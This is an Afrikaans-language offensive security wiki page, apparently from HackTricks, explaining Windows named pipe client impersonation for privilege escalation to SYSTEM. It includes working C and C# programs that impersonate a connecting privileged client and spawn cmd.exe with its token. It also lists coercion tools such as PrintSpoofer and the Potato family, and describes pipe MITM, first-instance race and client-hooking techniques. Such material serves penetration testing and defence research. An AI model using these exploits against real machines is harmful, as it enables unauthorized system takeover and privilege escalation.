# <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Kliëntnabootsing van benoemde pype

{{#include ../../banners/hacktricks-training.md}}

Named Pipe-kliëntnabootsing is ’n plaaslike voorregverhogingsmeganisme waardeur ’n benoemde-pyp-bedienerthread die sekuriteitskonteks kan aanneem van ’n kliënt wat daarmee verbind. In die praktyk kan ’n aanvaller wat kode met SeImpersonatePrivilege kan uitvoer, ’n bevoorregte kliënt (bv. ’n SYSTEM-diens) dwing om aan ’n aanvallerbeheerde pyp te verbind, ImpersonateNamedPipeClient aan te roep, die resulterende token na ’n primêre token te dupliseer en ’n proses as die kliënt (dikwels NT AUTHORITY\SYSTEM) te begin.<sup>[[2]](#references)</sup>

Hierdie bladsy fokus op die kerntegniek. Vir uitbuitingskettings van begin tot einde wat SYSTEM dwing om aan jou pyp te verbind, sien die Potato-familiebladsye waarna hieronder verwys word.

## <span class="translation-source-anchor" id="tldr"></span>Kortliks
- Skep ’n benoemde pyp: \\.\pipe\<random> en wag vir ’n verbinding.
- Laat ’n bevoorregte komponent daaraan verbind (spooler/DCOM/EFSRPC/ens.).
- Lees minstens een boodskap van die pyp en roep dan ImpersonateNamedPipeClient aan.
- Maak die nabootsingstoken van die huidige thread oop, DuplicateTokenEx(TokenPrimary) en CreateProcessWithTokenW/CreateProcessAsUser om ’n SYSTEM-proses te verkry.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="requirements-and-key-apis"></span>Vereistes en belangrike API’s
- Voorregte wat die oproepende proses/thread gewoonlik benodig:
  - SeImpersonatePrivilege om ’n verbindende kliënt suksesvol na te boots en CreateProcessWithTokenW te gebruik.
  - Alternatiewelik kan jy, nadat jy SYSTEM nageboots het, CreateProcessAsUser gebruik, waarvoor SeAssignPrimaryTokenPrivilege en SeIncreaseQuotaPrivilege moontlik nodig is (dit word bevredig wanneer jy SYSTEM naboots).
- Kern-API’s wat gebruik word:<sup>[[1]](#references)[[4]](#references)</sup>
  - SkepNamedPipe / KoppelNamedPipe
  - ReadFile/WriteFile (minstens een boodskap moet gelees word voordat nabootsing begin)
  - ImpersonateNamedPipeClient en RevertToSelf
  - OpenThreadToken, DuplicateTokenEx(TokenPrimary)
  - CreateProcessWithTokenW of CreateProcessAsUser
- Nabootsingsvlak: om nuttige aksies plaaslik uit te voer, moet die kliënt SecurityImpersonation toelaat (die verstek vir baie plaaslike RPC-/benoemde-pyp-kliënte). Kliënte kan dit verlaag met SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION wanneer hulle die pyp oopmaak.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="minimal-win32-workflow-c"></span>Minimale Win32-werkvloei (C)
```c
// Minimal skeleton (no error handling hardening for brevity)
#include <windows.h>
#include <stdio.h>

int main(void) {
    LPCSTR pipe = "\\\\.\\pipe\\evil";
    HANDLE hPipe = CreateNamedPipeA(
        pipe,
        PIPE_ACCESS_DUPLEX,
        PIPE_TYPE_MESSAGE | PIPE_READMODE_MESSAGE | PIPE_WAIT,
        1, 0, 0, 0, NULL);

    if (hPipe == INVALID_HANDLE_VALUE) return 1;

    // Wait for privileged client to connect (see Triggers section)
    if (!ConnectNamedPipe(hPipe, NULL)) return 2;

    // Read at least one message before impersonation
    char buf[4]; DWORD rb = 0; ReadFile(hPipe, buf, sizeof(buf), &rb, NULL);

    // Impersonate the last message sender
    if (!ImpersonateNamedPipeClient(hPipe)) return 3; // ERROR_CANNOT_IMPERSONATE==1368

    // Extract and duplicate the impersonation token into a primary token
    HANDLE impTok = NULL, priTok = NULL;
    if (!OpenThreadToken(GetCurrentThread(), TOKEN_ALL_ACCESS, FALSE, &impTok)) return 4;
    if (!DuplicateTokenEx(impTok, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &priTok)) return 5;

    // Spawn as the client (often SYSTEM). CreateProcessWithTokenW requires SeImpersonatePrivilege.
    STARTUPINFOW si = { .cb = sizeof(si) }; PROCESS_INFORMATION pi = {0};
    if (!CreateProcessWithTokenW(priTok, LOGON_NETCREDENTIALS_ONLY,
                                 L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                                 0, NULL, NULL, &si, &pi)) {
        // Fallback: CreateProcessAsUser after you already impersonated SYSTEM
        CreateProcessAsUserW(priTok, L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                             NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);
    }

    RevertToSelf(); // Restore original context
    return 0;
}
```
Notes:
- As ImpersonateNamedPipeClient ERROR_CANNOT_IMPERSONATE (1368) terugstuur, maak seker dat jy eers van die pyp lees en dat die kliënt nabootsing nie tot Identification-vlak beperk het nie.
- Gebruik verkieslik DuplicateTokenEx met SecurityImpersonation en TokenPrimary om ’n primêre token te skep wat geskik is vir proseskepping.

## <span class="translation-source-anchor" id="net-quick-example"></span>.NET-kitsvoorbeeld
In .NET kan NamedPipeServerStream naboots via RunAsClient. Sodra jy naboots, dupliseer die draadtoken en skep ’n proses.
```csharp
using System; using System.IO.Pipes; using System.Runtime.InteropServices; using System.Diagnostics;
class P {
  [DllImport("advapi32", SetLastError=true)] static extern bool OpenThreadToken(IntPtr t, uint a, bool o, out IntPtr h);
  [DllImport("advapi32", SetLastError=true)] static extern bool DuplicateTokenEx(IntPtr e, uint a, IntPtr sd, int il, int tt, out IntPtr p);
  [DllImport("advapi32", SetLastError=true, CharSet=CharSet.Unicode)] static extern bool CreateProcessWithTokenW(IntPtr hTok, int f, string app, string cmd, int c, IntPtr env, string cwd, ref ProcessStartInfo si, out Process pi);
  static void Main(){
    using var s = new NamedPipeServerStream("evil", PipeDirection.InOut, 1);
    s.WaitForConnection();
    // Ensure client sent something so the token is available
    s.RunAsClient(() => {
      IntPtr t; if(!OpenThreadToken(Process.GetCurrentProcess().Handle, 0xF01FF, false, out t)) return; // TOKEN_ALL_ACCESS
      IntPtr p; if(!DuplicateTokenEx(t, 0xF01FF, IntPtr.Zero, 2, 1, out p)) return; // SecurityImpersonation, TokenPrimary
      var psi = new ProcessStartInfo("C\\Windows\\System32\\cmd.exe");
      Process pi; CreateProcessWithTokenW(p, 2, null, null, 0, IntPtr.Zero, null, ref psi, out pi);
    });
  }
}
```

## <span class="translation-source-anchor" id="common-triggerscoercions-to-get-system-to-your-pipe"></span>Algemene snellers/dwangmetodes om SYSTEM na jou pyp te kry
Hierdie tegnieke dwing bevoorregte dienste om aan jou benoemde pyp te koppel, sodat jy hulle kan naboots:
- Print Spooler-RPC-sneller (PrintSpoofer)
- DCOM-aktivering/NTLM-refleksievariante (RoguePotato/JuicyPotato[NG], GodPotato)
- EFSRPC-pype (EfsPotato/SharpEfsPotato)

Sien gedetailleerde gebruik en versoenbaarheid hier:

-
{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}
-
{{#ref}}
juicypotato.md
{{#endref}}

As jy net ’n volledige voorbeeld nodig het van hoe om die pyp te skep en nabootsing te gebruik om SYSTEM vanaf ’n dienssneller te begin, sien:

-
{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}
-
{{#ref}}
service-triggers.md
{{#endref}}

## <span class="translation-source-anchor" id="named-pipe-ipc-abuse--mitm-acls-first-instance-races-client-hooking"></span>Misbruik van benoemde pyp-IPC en MITM (ACL’s, eerstens-instansie-wedlope, kliënthaakwerk)

Wanneer ’n bevoorregte diens en ’n proses met lae voorregte oor `\\.\pipe\...` kommunikeer, behandel die pyp soos enige ander onbetroubare IPC-grens. Benewens klassieke nabootsing aan die bedienerkant, kan swak pyp-ACL’s, onveilige skeppingsvlae en vertrouebesluite aan die kliëntkant almal plaaslike voorregte-eskalasieprimitiewe word.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-candidate-pipes-first"></span>Tel eers kandidaatpype op
- Lys pype vinnig vanuit PowerShell: `Get-ChildItem \\.\pipe\`
- Sysinternals `pipelist64.exe` is nuttig om instansietellings en pype met enkele instansies op te spoor.
- Gee voorkeur aan name wat deur dienste gebruik word wat as `SYSTEM` loop, veral hulpprogramme, bywerkprogramme, lanseerders en UI-tussengangers.

### <span class="translation-source-anchor" id="mitm-via-permissive-dacls-and-extra-pipe-instances"></span>MITM via permissiewe DACL’s en ekstra pypinstansies
- Enige proses wat met ’n bevoorregte bediener kan kommunikeer, kan reeds sy protokol fuzzen en na bevoorregte werkwoorde soek.<sup>[[7]](#references)</sup>
- Die interessanter geval is wanneer die DACL `FILE_GENERIC_WRITE`/`GENERIC_WRITE` op die pypobjek toestaan. Op benoemde pype sluit dit implisiet `FILE_CREATE_PIPE_INSTANCE` in (`FILE_APPEND_DATA` deel dieselfde bis), sodat ’n aanvaller nog ’n bedienerinstansie met dieselfde naam kan skep.
- Omdat instansies in FIFO-volgorde gepaar word, kan instansies wat deur ’n aanvaller geskep is en wettige instansies deurmekaar voorkom: skep ’n skelm instansie met `CreateNamedPipe`, maak dan dieselfde pypnaam oop met `CreateFile`, en wag totdat ’n werklike kliënt by die skelm bedienerinstansie uitkom.
- Resultaat: neem bevoorregte IPC waar, wysig dit, stuur dit deur of desinchroniseer dit sonder dat jy die oorspronklike bedienerproses hoef te besit.

### <span class="translation-source-anchor" id="first-instance-race-on-pipe-security-descriptors"></span>Eerstens-instansie-wedloop op pypsekuriteitsbeskrywings
- `lpSecurityAttributes` definieer die DACL slegs wanneer die eerste instansie van ’n pypnaam geskep word.<sup>[[4]](#references)[[7]](#references)</sup>
- As ’n bevoorregte diens laat begin en nie `FILE_FLAG_FIRST_PIPE_INSTANCE` gebruik nie, kan ’n aanvaller die pypnaam vooraf met ’n permissiewe DACL skep en die diens dan later instansies laat skep binne die sekuriteitskonteks wat die aanvaller gekies het.
- Dit verander diensaanvang in ’n wedlooptoestand: wen die eerste instansie, en koppel dan aan latere kliënte of voer ’n MITM-aanval daarop uit deur die verswakte ACL te gebruik.
- ’n Versagtingsmaatreël vir verdedigers, en ’n belangrike nagaanpunt vir aanvallers: kyk of `CreateNamedPipe(..., dwOpenMode, ...)` `FILE_FLAG_FIRST_PIPE_INSTANCE` insluit. Indien nie, toets of die pyp vooraf geskep kan word voordat die diens begin.

### <span class="translation-source-anchor" id="pidsignature-checks-are-hardening-not-a-boundary"></span>PID-/handtekeningkontroles is verharding, nie ’n grens nie
- Sommige produkte probeer toegang beperk deur `GetNamedPipeClientProcessId`, die prosesbeeldpad of die Authenticode-ondertekenaar van die koppelende kliënt na te gaan.<sup>[[7]](#references)</sup>
- Dit help net totdat jy kode in die wettige kliënt inspuit: sodra jy binne die vertroude proses is, erf jy presies die PID-/beeld-/handtekeningkonteks wat die bediener verwag.
- Vir toepassings met ’n gesplete lessenaar is dit dikwels makliker om die laevoorreg-UI-/helperproses te instrumenteer as om die `SYSTEM`-diens direk aan te val.

### <span class="translation-source-anchor" id="hook-the-client-according-to-its-io-model"></span>Haak die kliënt volgens sy I/O-model
- Sinchroniese I/O: onderskep `NtWriteFile` voordat die stelseloproep die buffer verbruik, en inspekteer/pleister `NtReadFile` nadat dit terugkeer.<sup>[[7]](#references)</sup>
- Oorvleuelende I/O: stoor die `OVERLAPPED`/`IoStatusBlock` wat in `NtReadFile` waargeneem is, en inspekteer dan die buffer nadat `GetOverlappedResult` voltooi is of die relevante wagoperasie voltooi is.
- Voltooiingspoorte: `GetQueuedCompletionStatus` bereik `NtRemoveIoCompletion`; die teruggekeerde `ApcContext` skakel terug na die `OVERLAPPED` wat deur die oorspronklike leesbewerking gebruik is—die regte aanknopingspunt om die buffer te vind wat nou gevul is.
- Voltooiingsroetines (`ReadFileEx`): die voltooiingsterugroepfunksie word as ’n APC afgelewer. As jy teruggestuurde data wil peuter of sintetiese antwoorde wil inspuit, haak die werklike voltooiingsroetine; gebruik vir pasgemaakte inspuiting ’n `QueueUserAPC`-versender met een argument wat die roetine se drie verwagte argumente rekonstrueer.<sup>[[5]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="tooling-notes"></span>Gereedskapnotas
- [pipetap](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/) stuur benoemde-pyp-verkeer deur ’n ingespuite helper-DLL en bied ’n Burp-agtige werkvloei vir redigering/herhaling.<sup>[[6]](#references)</sup>
- [thats_no_pipe](https://github.com/synacktiv/thats_no_pipe) gebruik ’n Frida-gebaseerde benadering en fokus op die haak van `NtReadFile`/`NtWriteFile` plus die bogenoemde asinkrone/voltooiingsaanknopingspunte, en stuur dan verkeer aan na ’n WebSocket-gebaseerde redigeringswerkvloei.<sup>[[7]](#references)[[8]](#references)</sup>

```bash
pip install pipetap
```

```python
import pipetap
client = pipetap.Client(("127.0.0.1", 47001))
client.write(b"OP\x00\x01...")
```

### <span class="translation-source-anchor" id="operational-considerations"></span>Bedryfsoorwegings
- Benoemde pype het lae latensie; lang pouses terwyl buffers geredigeer word, kan brose dienste laat vashaak.<sup>[[7]](#references)</sup>
- Kliënte wat oorvleuelende I/O, voltooiingspoorte of APC’s gebruik, vereis ander hake as eenvoudige `ReadFile`/`WriteFile`-omleidings.
- Inspuiting in die vertroude kliënt is opvallend en is oor die algemeen die beste vir uitbuitingsontwikkeling, protokolomkering of fuzzing in ’n plaaslike laboratorium.

## <span class="translation-source-anchor" id="troubleshooting-and-gotchas"></span>Probleemoplossing en slaggate
- Jy moet minstens een boodskap uit die pyp lees voordat jy ImpersonateNamedPipeClient aanroep; anders kry jy ERROR_CANNOT_IMPERSONATE (1368).<sup>[[1]](#references)</sup>
- As die kliënt met SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION koppel, kan die bediener nie ten volle naboots nie; kontroleer die nabootsingsvlak van die token via GetTokenInformation(TokenImpersonationLevel).<sup>[[3]](#references)</sup>
- CreateProcessWithTokenW vereis SeImpersonatePrivilege vir die aanroeper. As dit met ERROR_PRIVILEGE_NOT_HELD (1314) misluk, gebruik CreateProcessAsUser nadat jy reeds SYSTEM nageboots het.
- Maak seker dat jou pyp se sekuriteitsbeskrywer die teikendiens toelaat om te koppel as jy dit verhard; by verstek is pype onder \\.\pipe toeganklik volgens die bediener se DACL.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Windows: dokumentasie oor ImpersonateNamedPipeClient](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-impersonatenamedpipeclient)
- [2] [ired.team: Windows-eskalasie van voorregte via benoemde pype](https://ired.team/offensive-security/privilege-escalation/windows-namedpipes-privilege-escalation)
- [3] [Microsoft: Sekuriteit en toegangsregte vir benoemde pype](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-security-and-access-rights)
- [4] [Microsoft: CreateNamedPipe-funksie](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createnamedpipea)
- [5] [Microsoft: Benoemde-pypbediener wat voltooiingsroetines gebruik](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-server-using-completion-routines)
- [6] [pipetap – ’n Windows-instrument vir benoemde-pyp-proksie](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/)
- [7] [Synacktiv: Haak by Windows-benoemde pype in](https://www.synacktiv.com/en/publications/hooking-windows-named-pipes.html)
- [8] [Synacktiv: dit_is_geen_pipe](https://github.com/synacktiv/thats_no_pipe)

{{#include ../../banners/hacktricks-training.md}}
